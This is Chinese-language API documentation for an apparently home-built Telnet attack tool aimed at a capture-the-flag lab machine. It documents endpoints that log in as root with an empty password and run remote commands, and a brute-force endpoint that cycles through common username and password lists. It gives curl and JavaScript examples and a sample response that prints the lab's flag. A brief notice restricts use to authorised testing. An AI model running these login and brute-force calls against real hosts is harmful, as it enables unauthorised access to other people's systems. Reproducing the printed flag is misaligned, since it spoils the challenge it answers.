# Telnet漏洞利用API使用说明

## API端点

### 1. 测试连接
```
GET /api/telnet/test/{host}?port=23
```

**示例**:
```bash
curl http://localhost:8000/api/telnet/test/10.129.98.72?port=23
```

**响应**:
```json
{
  "success": true,
  "message": "端口 23 开放",
  "host": "10.129.98.72",
  "port": 23
}
```

---

### 2. 利用Telnet漏洞
```
POST /api/telnet/exploit
```

**请求体**:
```json
{
  "host": "10.129.98.72",
  "port": 23,
  "username": "root",
  "password": "",
  "commands": ["cat flag.txt", "whoami"],
  "timeout": 10
}
```

**响应**:
```json
{
  "success": true,
  "output": "Welcome to Ubuntu...\nroot@meow:~# cat flag.txt\nb40abdfe23665f766f9c61ecba8a4c19\n...",
  "flag": "b40abdfe23665f766f9c61ecba8a4c19",
  "commands": ["cat flag.txt", "whoami"],
  "credentials": {
    "username": "root",
    "password": "(空)"
  }
}
```

**示例**:
```bash
curl -X POST http://localhost:8000/api/telnet/exploit \
  -H "Content-Type: application/json" \
  -d '{
    "host": "10.129.98.72",
    "username": "root",
    "password": "",
    "commands": ["cat flag.txt"]
  }'
```

---

### 3. 暴力破解
```
POST /api/telnet/brute-force
```

**请求体**:
```json
{
  "host": "10.129.98.72",
  "port": 23,
  "usernames": ["root", "admin", "user"],
  "passwords": ["", "admin", "123456"],
  "timeout": 10
}
```

**响应**:
```json
{
  "success": true,
  "credentials": {
    "username": "root",
    "password": "(空)"
  },
  "message": "成功破解! 用户名: root, 密码: (空)"
}
```

**示例**:
```bash
curl -X POST http://localhost:8000/api/telnet/brute-force \
  -H "Content-Type: application/json" \
  -d '{
    "host": "10.129.98.72",
    "usernames": ["root", "admin"],
    "passwords": ["", "admin"]
  }'
```

---

## 前端集成示例

### JavaScript/Fetch
```javascript
// 测试连接
async function testTelnet(host, port = 23) {
  const response = await fetch(`/api/telnet/test/${host}?port=${port}`);
  return await response.json();
}

// 利用漏洞
async function exploitTelnet(host, username, password, commands) {
  const response = await fetch('/api/telnet/exploit', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      host,
      username,
      password,
      commands
    })
  });
  return await response.json();
}

// 暴力破解
async function bruteForceTelnet(host, usernames, passwords) {
  const response = await fetch('/api/telnet/brute-force', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      host,
      usernames,
      passwords
    })
  });
  return await response.json();
}

// 使用示例
const result = await exploitTelnet(
  '10.129.98.72',
  'root',
  '',
  ['cat flag.txt']
);

if (result.success) {
  console.log('Flag:', result.flag);
  console.log('输出:', result.output);
}
```

---

## 参数说明

### exploit端点
- `host` (必需): 目标IP地址
- `port` (可选): 端口号，默认23
- `username` (可选): 用户名，默认"root"
- `password` (可选): 密码，默认空字符串
- `commands` (可选): 命令列表，默认["cat flag.txt", "whoami", "id", "uname -a"]
- `timeout` (可选): 超时时间（秒），默认10

### brute-force端点
- `host` (必需): 目标IP地址
- `port` (可选): 端口号，默认23
- `usernames` (可选): 用户名列表，默认["root", "admin", "user", "guest"]
- `passwords` (可选): 密码列表，默认["", "admin", "password", "123456"]
- `timeout` (可选): 超时时间（秒），默认10

---

## 错误处理

所有API在失败时返回：
```json
{
  "success": false,
  "error": "错误信息"
}
```

HTTP状态码：
- 200: 成功
- 500: 服务器错误

---

## 安全提示

⚠️ **仅用于授权的渗透测试**
- 确保有合法授权
- 仅在CTF环境或授权测试中使用
- 遵守当地法律法规

---

## 启动服务器

```bash
cd backend
python main.py
```

服务器将在 `http://localhost:8000` 启动

API文档: `http://localhost:8000/docs`
